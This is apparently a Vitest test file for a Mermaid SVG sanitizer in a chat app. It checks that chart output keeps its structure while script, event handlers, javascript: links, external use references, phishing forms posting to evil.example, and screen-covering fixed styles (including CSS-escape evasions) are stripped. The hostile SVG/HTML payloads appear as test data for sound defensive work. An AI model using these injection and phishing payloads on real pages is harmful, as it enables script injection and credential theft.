// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { sanitizeMermaidSvg } from '../mermaidSvg';

// 47d: the SVG the Mermaid frame sends back is cleaned by the app before it
// goes into the page, whatever the frame did.

// The shape of mermaid's own output: a style, markers, a group per node with
// an HTML label in a foreignObject, and an edge path.
const chart = `<svg xmlns="http://www.w3.org/2000/svg" id="m1" width="100%" viewBox="0 0 200 100" role="graphics-document document" aria-roledescription="flowchart-v2">
<style>#m1{font-family:sans-serif;fill:#333}#m1 .node rect{fill:#ececff;stroke:#9370db}</style>
<g><marker id="m1_flowchart-v2-pointEnd" viewBox="0 0 10 10" refX="5" refY="5" markerUnits="userSpaceOnUse" markerWidth="8" markerHeight="8" orient="auto"><path d="M 0 0 L 10 5 L 0 10 z" class="arrowMarkerPath"/></marker></g>
<g class="root"><g class="nodes"><g class="node default" id="flowchart-A-0" transform="translate(50, 30)"><rect class="basic label-container" x="-20" y="-15" width="40" height="30"/>
<g class="label" transform="translate(-10, -8)"><foreignObject width="20" height="16"><div xmlns="http://www.w3.org/1999/xhtml" style="display: inline-block; white-space: nowrap;"><span class="nodeLabel"><p>Start <b>here</b></p></span></div></foreignObject></g></g></g>
<g class="edgePaths"><path d="M70,30L120,30" class="edge-thickness-normal" marker-end="url(#m1_flowchart-v2-pointEnd)"/></g></g></svg>`;

describe('sanitizeMermaidSvg', () => {
    it('keeps what a chart is made of', () => {
        const out = sanitizeMermaidSvg(chart);
        const doc = new DOMParser().parseFromString(out, 'text/html');
        expect(doc.querySelector('svg')?.getAttribute('viewBox')).toBe('0 0 200 100');
        expect(doc.querySelector('style')?.textContent).toContain('#m1 .node rect');
        expect(doc.querySelector('marker')).not.toBeNull();
        expect(doc.querySelector('path[marker-end]')?.getAttribute('marker-end')).toBe('url(#m1_flowchart-v2-pointEnd)');
        expect(doc.querySelector('foreignObject')).not.toBeNull();
        expect(doc.querySelector('foreignObject .nodeLabel b')?.textContent).toBe('here');
        expect(doc.querySelector('g.node')?.getAttribute('transform')).toBe('translate(50, 30)');
    });

    it('drops script, handlers, javascript: links and frames', () => {
        const out = sanitizeMermaidSvg(
            `<svg xmlns="http://www.w3.org/2000/svg" onload="steal()"><script>steal()</script>` +
                `<g onclick="steal()"><a href="javascript:steal()"><text>x</text></a></g>` +
                `<foreignObject><iframe src="https://evil.example/"></iframe><img src="x" onerror="steal()"><div onmouseover="steal()">t</div></foreignObject>` +
                `<animate attributeName="href" values="javascript:steal()"/><set attributeName="href" to="javascript:steal()"/></svg>`,
        );
        for (const bad of ['<script', 'onload', 'onclick', 'onerror', 'onmouseover', 'javascript:', '<iframe', '<animate', '<set']) {
            expect(out, bad).not.toContain(bad);
        }
        expect(out).toContain('<text>x</text>');
    });

    it('lets a use point only inside the document', () => {
        const out = sanitizeMermaidSvg(
            `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><use href="https://evil.example/a.svg#x"/><use xlink:href="//evil.example/a.svg#x"/><use href="#local"/></svg>`,
        );
        const doc = new DOMParser().parseFromString(out, 'text/html');
        const uses = Array.from(doc.querySelectorAll('use'));
        expect(uses).toHaveLength(3);
        expect(uses.map((u) => u.getAttribute('href') ?? u.getAttribute('xlink:href'))).toEqual([null, null, '#local']);
    });

    it('returns an empty answer as it is', () => {
        expect(sanitizeMermaidSvg('')).toBe('');
    });

    // What a chart's label (HTML in a foreignObject) must not bring to the chat's page: the chat's own markers, a form, a claim to be a dialog,
    // a place in the tab order, an id of the page's to take (`#spoof`), a box pinned to the screen. The page draws this markup as it is.
    const label = (html: string) => `<svg xmlns="http://www.w3.org/2000/svg" id="m" role="graphics-document document" viewBox="0 0 10 10"><g id="m-node" role="graphics-symbol" data-look="classic" data-id="A"><foreignObject>${html}</foreignObject></g></svg>`;
    const parse = (out: string) => new DOMParser().parseFromString(out, 'text/html');

    it('drops the chat\'s own markers, and keeps the data attributes mermaid\'s own style reads', () => {
        const out = sanitizeMermaidSvg(label(`<div xmlns="http://www.w3.org/1999/xhtml" data-chat-modal="1e999" data-chat-inert="" data-ai-chat-layer="" data-chat-keys="x" data-chat-theme="light" data-row-key="r" data-ai-chat-x="y" data-chat-initial-focus="">X</div>`));
        const doc = parse(out);
        expect(doc.querySelector('[data-chat-modal], [data-chat-inert], [data-ai-chat-layer], [data-chat-keys], [data-chat-theme], [data-row-key], [data-ai-chat-x], [data-chat-initial-focus]')).toBeNull();
        expect(doc.querySelector('g')?.getAttribute('data-look')).toBe('classic');
        expect(doc.querySelector('g')?.getAttribute('data-id')).toBe('A');
        expect(doc.querySelector('foreignObject div')?.textContent).toBe('X');
    });

    it('draws no form and nothing to type into or press, no picture or sound that loads, no dialog, no fold', () => {
        const out = sanitizeMermaidSvg(label(
            `<form xmlns="http://www.w3.org/1999/xhtml" action="https://evil.example/login" method="post"><input type="password" name="pw"><input type="submit" value="Sign in"><button formaction="https://evil.example/">b</button>` +
            `<textarea>t</textarea><select><option>o</option></select><fieldset>f</fieldset></form>` +
            `<video src="https://evil.example/v.mp4" autoplay></video><audio src="https://evil.example/a.mp3" autoplay></audio><details open><summary>s</summary>d</details><dialog open>d</dialog><button>b2</button>`,
        ));
        for (const tag of ['form', 'input', 'button', 'textarea', 'select', 'option', 'fieldset', 'video', 'audio', 'details', 'summary', 'dialog', 'source', 'track']) {
            expect(parse(out).querySelector(tag), tag).toBeNull();
        }
        expect(out).not.toMatch(/evil\.example|formaction|action=|password/);
    });

    it('draws no claim to be a dialog or a button, no place in the tab order, no access key, no id on a label, no class of the chat\'s', () => {
        const out = sanitizeMermaidSvg(label(
            `<div xmlns="http://www.w3.org/1999/xhtml" id="spoof" name="getElementById" role="dialog" tabindex="0" accesskey="x" autofocus contenteditable="true" class="chat-md-code-copy modal-backdrop nodeLabel">X</div>` +
            `<span xmlns="http://www.w3.org/1999/xhtml" role="button" class="ai-chat-thing">Y</span>`,
        ));
        const doc = parse(out);
        const html = doc.querySelector('foreignObject div')!;
        for (const attribute of ['id', 'name', 'role', 'tabindex', 'accesskey', 'autofocus', 'contenteditable']) expect(html.hasAttribute(attribute), attribute).toBe(false);
        // The class that is the chart's own stays; the chat's own names do not.
        expect(html.getAttribute('class')).toBe('modal-backdrop nodeLabel');
        expect(doc.querySelector('foreignObject span')?.hasAttribute('class')).toBe(false);
        expect(doc.querySelector('foreignObject span')?.hasAttribute('role')).toBe(false);
        expect(doc.querySelectorAll('[role="dialog"], [role="button"], [tabindex], #spoof').length).toBe(0);
        // Even a role of the graphics kind is the SVG's: a label's HTML takes none.
        expect(parse(sanitizeMermaidSvg(label('<p xmlns="http://www.w3.org/1999/xhtml" role="graphics-symbol">z</p>'))).querySelector('foreignObject p')?.hasAttribute('role')).toBe(false);
    });

    it('keeps the ids and the roles that are the chart\'s own (the svg\'s: its markers, its graphics roles)', () => {
        const out = sanitizeMermaidSvg(label(`<div xmlns="http://www.w3.org/1999/xhtml">X</div>`));
        const doc = parse(out);
        expect(doc.querySelector('svg')?.getAttribute('id')).toBe('m');
        expect(doc.querySelector('svg')?.getAttribute('role')).toBe('graphics-document document');
        expect(doc.querySelector('g')?.getAttribute('id')).toBe('m-node');
        expect(doc.querySelector('g')?.getAttribute('role')).toBe('graphics-symbol');
        // A role of the chart's own kind on an svg element: only the graphics ones.
        expect(parse(sanitizeMermaidSvg('<svg xmlns="http://www.w3.org/2000/svg"><g role="dialog"/><g role="button"/></svg>')).querySelectorAll('[role]').length).toBe(0);
    });

    it('draws no box pinned to the screen from a label (`position: fixed` and `sticky`), and keeps the rest of its style', () => {
        const out = sanitizeMermaidSvg(label(`<div xmlns="http://www.w3.org/1999/xhtml" style="position: fixed; inset: 0; z-index: 99999; background: red">cover</div><div xmlns="http://www.w3.org/1999/xhtml" style="POSITION:sticky;top:0">s</div><div xmlns="http://www.w3.org/1999/xhtml" style="display: inline-block; white-space: nowrap;">ok</div>`));
        expect(out).not.toMatch(/position\s*:\s*(fixed|sticky)/i);
        expect(parse(out).querySelectorAll('div')[2]?.getAttribute('style')).toContain('white-space: nowrap');
    });

    it('reads a pinned position as the browser does, not as text', () => {
        for (const style of ['position:/**/fixed;top:0', 'position/**/:/* a */ sticky', 'posi\\74ion:fixed', 'position:f\\69xed', 'position:fixed!important', 'position:var(--p,fixed)']) {
            const out = sanitizeMermaidSvg(label(`<div xmlns="http://www.w3.org/1999/xhtml" style="${style}">cover</div>`));
            expect(parse(out).querySelector('div')?.hasAttribute('style'), style).toBe(false);
        }
        const kept = sanitizeMermaidSvg(label('<div xmlns="http://www.w3.org/1999/xhtml" style="position: relative; color: red">x</div>'));
        expect(parse(kept).querySelector('div')?.getAttribute('style')).toContain('relative');
    });
});

